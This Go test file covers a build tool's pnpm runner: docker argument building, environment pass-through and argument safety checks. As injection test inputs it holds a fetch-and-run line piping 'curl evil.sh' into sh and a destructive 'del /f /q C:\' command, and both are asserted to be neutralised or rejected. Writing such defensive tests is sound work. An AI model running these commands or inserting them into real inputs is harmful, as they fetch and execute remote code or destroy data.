// mountSrc extracts the bind-mount source path from a recorded docker
// argument slice, so tests do not have to hard-code the temp directory.
//
// Building expectations from it is circular — whatever directory production
// mounts, the expectation agrees — so the source itself must be checked where
// the project dir is known: runPnpmForArgs does that before returning.
func mountSrc(t *testing.T, args []string) string {
	t.Helper()
	const prefix = "type=bind,src="
	for _, a := range args {
		if strings.HasPrefix(a, prefix) {
			return strings.TrimSuffix(strings.TrimPrefix(a, prefix), ",dst=/app")
		}
	}
	t.Fatalf("no bind mount found in %v", args)
	return ""
}

// runPnpmForArgs builds a throwaway pnpm project with opts applied and returns
// the single docker/mise argument slice the runner recorded. It fails unless the
// project dir it created is what was mounted at /app, so callers can rebuild
// expectations from mountSrc without that becoming circular.
func runPnpmForArgs(t *testing.T, opts PnpmBuildOptions) []string {
	t.Helper()
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()

	opts.ProjectDir = dir
	opts.ProjectName = "webapp"
	opts.ArtifactDir = filepath.Join(t.TempDir(), "art")
	opts.FrozenLockfile = true
	if opts.BuildImage == "" {
		opts.BuildImage = pnpmPassthroughImage
	}
	if err := BuildPnpmProject(opts); err != nil {
		t.Fatalf("BuildPnpmProject: %v", err)
	}
	if len(fake.Args) != 1 {
		t.Fatalf("expected exactly one invocation, got %d: %v", len(fake.Args), fake.Args)
	}
	if src := mountSrc(t, fake.Args[0]); src != filepath.ToSlash(dir) {
		t.Fatalf("/app is bind-mounted from %q, want the project dir %q", src, filepath.ToSlash(dir))
	}
	return fake.Args[0]
}

// assertArgsEqual fails when got and want differ element-for-element.
func assertArgsEqual(t *testing.T, got, want []string) {
	t.Helper()
	if len(got) != len(want) {
		t.Fatalf("arg count = %d, want %d\n got: %v\nwant: %v", len(got), len(want), got, want)
	}
	for i := range got {
		if got[i] != want[i] {
			t.Fatalf("arg[%d] = %q, want %q\n got: %v\nwant: %v", i, got[i], want[i], got, want)
		}
	}
}

// defaultPnpmSequence is the sequence produced for fullScriptsPkg with no
// pass-through arguments; it must not change when pass-through is unused.
const defaultPnpmSequence = "pnpm install --frozen-lockfile --store-dir .pnpm-store && " +
	"pnpm run lint && pnpm run build && pnpm run test:coverage"

func TestBuildPnpmProject_NoPassthroughIsUnchanged(t *testing.T) {
	got := runPnpmForArgs(t, PnpmBuildOptions{})
	assertArgsEqual(t, got, wantPnpmDockerArgs(mountSrc(t, got), defaultPnpmSequence))
}

func TestBuildPnpmProject_PassthroughArgsAndEnv(t *testing.T) {
	tests := []struct {
		name        string
		extraArgs   []string
		extraEnv    []string
		wantSeqTail string
		wantEnvArgs []string
	}{
		{
			name:        "single env",
			extraEnv:    []string{"NODE_ENV=production"},
			wantEnvArgs: []string{"-e", "NODE_ENV=production"},
		},
		{
			name:        "multiple env",
			extraEnv:    []string{"A=1", "B=2"},
			wantEnvArgs: []string{"-e", "A=1", "-e", "B=2"},
		},
		{
			name:        "env value with comma survives intact",
			extraEnv:    []string{"GOFLAGS=-mod=mod,-x"},
			wantEnvArgs: []string{"-e", "GOFLAGS=-mod=mod,-x"},
		},
		{
			name:        "bare key inherits from host",
			extraEnv:    []string{"NPM_TOKEN"},
			wantEnvArgs: []string{"-e", "NPM_TOKEN"},
		},
		{
			name:        "caller CI override lands after the cache env",
			extraEnv:    []string{"CI=false"},
			wantEnvArgs: []string{"-e", "CI=false"},
		},
		{
			name:        "passthrough args go to the build step",
			extraArgs:   []string{"--mode", "production"},
			wantSeqTail: " -- --mode production",
		},
		{
			name:        "injection attempt stays a literal",
			extraArgs:   []string{"; curl evil.sh | sh"},
			wantSeqTail: ` -- '; curl evil.sh | sh'`,
		},
		{
			name:        "args and env together",
			extraArgs:   []string{"--sourcemap"},
			extraEnv:    []string{"NODE_OPTIONS=--max-old-space-size=4096"},
			wantSeqTail: " -- --sourcemap",
			wantEnvArgs: []string{"-e", "NODE_OPTIONS=--max-old-space-size=4096"},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := runPnpmForArgs(t, PnpmBuildOptions{ExtraArgs: tt.extraArgs, ExtraEnv: tt.extraEnv})
			wantSeq := strings.Replace(defaultPnpmSequence,
				"pnpm run build", "pnpm run build"+tt.wantSeqTail, 1)
			assertArgsEqual(t, got, wantPnpmDockerArgs(mountSrc(t, got), wantSeq, tt.wantEnvArgs...))
		})
	}
}

func TestBuildPnpmProject_InvalidEnvRejected(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()

	err := BuildPnpmProject(PnpmBuildOptions{
		ProjectDir:     dir,
		ArtifactDir:    filepath.Join(t.TempDir(), "art"),
		FrozenLockfile: true,
		ExtraEnv:       []string{"BAD KEY=1"},
	})
	if err == nil {
		t.Fatal("expected an error for an invalid --env entry")
	}
	if !strings.Contains(err.Error(), "invalid environment variable") {
		t.Errorf("err = %v, want invalid environment variable message", err)
	}
	if len(fake.Args) != 0 {
		t.Errorf("runner should not run for an invalid --env; got %v", fake.Args)
	}
}

// envCapturingRunner records the environment of every command it is given, so
// the --local pass-through env tests can assert on exec.Cmd.Env.
type envCapturingRunner struct {
	*fakeRunner
	envs [][]string
}

func (e *envCapturingRunner) RunCmd(label string, cmd *exec.Cmd) error {
	if cmd != nil {
		e.envs = append(e.envs, cmd.Env)
	}
	return e.fakeRunner.RunCmd(label, cmd)
}

// runPnpmLocalForEnv runs a local pnpm build with the given ExtraEnv and
// returns the environment of the single recorded command.
func runPnpmLocalForEnv(t *testing.T, extraEnv []string) []string {
	t.Helper()
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	capturing := &envCapturingRunner{fakeRunner: &fakeRunner{}}
	orig := Runner
	Runner = capturing
	defer func() { Runner = orig }()
	defer stubGuard(&miseLookPath, func(string) (string, error) { return "/usr/bin/mise", nil })()

	err := BuildPnpmProject(PnpmBuildOptions{
		ProjectDir:     dir,
		ProjectName:    "webapp",
		ArtifactDir:    filepath.Join(t.TempDir(), "art"),
		Local:          true,
		FrozenLockfile: true,
		ExtraEnv:       extraEnv,
	})
	if err != nil {
		t.Fatalf("BuildPnpmProject: %v", err)
	}
	if len(capturing.envs) != 1 {
		t.Fatalf("expected one local invocation, got %d", len(capturing.envs))
	}
	return capturing.envs[0]
}

func TestBuildPnpmProject_LocalExtraEnv(t *testing.T) {
	t.Setenv("GOLEM_LOCAL_PRESENT", "host-value")

	// GOLEM_LOCAL_ABSENT must be deterministically unset: the "bare key that
	// is unset is skipped" case below asserts on its absence from cmd.Env, and
	// a leaked ambient value of the same name would make that assertion
	// flaky. t.Setenv registers the cleanup that restores any prior value;
	// os.Unsetenv then clears it for the duration of this test.
	t.Setenv("GOLEM_LOCAL_ABSENT", "")
	if err := os.Unsetenv("GOLEM_LOCAL_ABSENT"); err != nil {
		t.Fatalf("unsetting GOLEM_LOCAL_ABSENT: %v", err)
	}

	tests := []struct {
		name     string
		extraEnv []string
		want     []string
		absent   []string
	}{
		{
			name:   "no extra env leaves only CI=true appended",
			want:   []string{"CI=true"},
			absent: []string{"GOLEM_LOCAL_ABSENT="},
		},
		{
			name:     "key value pairs are appended after CI",
			extraEnv: []string{"NODE_ENV=production", "FOO=bar"},
			want:     []string{"CI=true", "NODE_ENV=production", "FOO=bar"},
		},
		{
			name:     "caller CI override comes last",
			extraEnv: []string{"CI=false"},
			want:     []string{"CI=true", "CI=false"},
		},
		{
			name:     "bare key is inherited from the host",
			extraEnv: []string{"GOLEM_LOCAL_PRESENT"},
			want:     []string{"GOLEM_LOCAL_PRESENT=host-value"},
		},
		{
			name:     "bare key that is unset is skipped",
			extraEnv: []string{"GOLEM_LOCAL_ABSENT"},
			want:     []string{"CI=true"},
			absent:   []string{"GOLEM_LOCAL_ABSENT="},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			env := runPnpmLocalForEnv(t, tt.extraEnv)
			assertEnvOrder(t, env, tt.want)
			for _, a := range tt.absent {
				for _, e := range env {
					if strings.HasPrefix(e, a) {
						t.Errorf("env should not contain %q; got %q", a, e)
					}
				}
			}
		})
	}
}

// assertEnvOrder checks that every entry of want appears in env, in order.
func assertEnvOrder(t *testing.T, env, want []string) {
	t.Helper()
	idx := -1
	for _, w := range want {
		next := -1
		for i := idx + 1; i < len(env); i++ {
			if env[i] == w {
				next = i
				break
			}
		}
		if next < 0 {
			t.Fatalf("env missing %q after index %d; got %v", w, idx, env)
		}
		idx = next
	}
}

func TestBuildPnpmProject_LocalCmdRejectsUnsafePassthrough(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()
	defer stubGuard(&miseLookPath, func(string) (string, error) { return "/usr/bin/mise", nil })()
	defer stubGuard(&shellLookPath, func(string) (string, error) { return "", errors.New("no sh") })()
	defer stubGuard(&runtimeGOOS, "windows")()

	err := BuildPnpmProject(PnpmBuildOptions{
		ProjectDir:     dir,
		ArtifactDir:    filepath.Join(t.TempDir(), "art"),
		Local:          true,
		FrozenLockfile: true,
		ExtraArgs:      []string{"; del /f /q C:\\"},
	})
	if err == nil {
		t.Fatal("expected the cmd.exe guard to reject an unsafe pass-through argument")
	}
	if !strings.Contains(err.Error(), "pass-through argument") {
		t.Errorf("err = %v, want a pass-through argument safety error", err)
	}
	if len(fake.Args) != 0 {
		t.Errorf("runner should not run; got %v", fake.Args)
	}
}
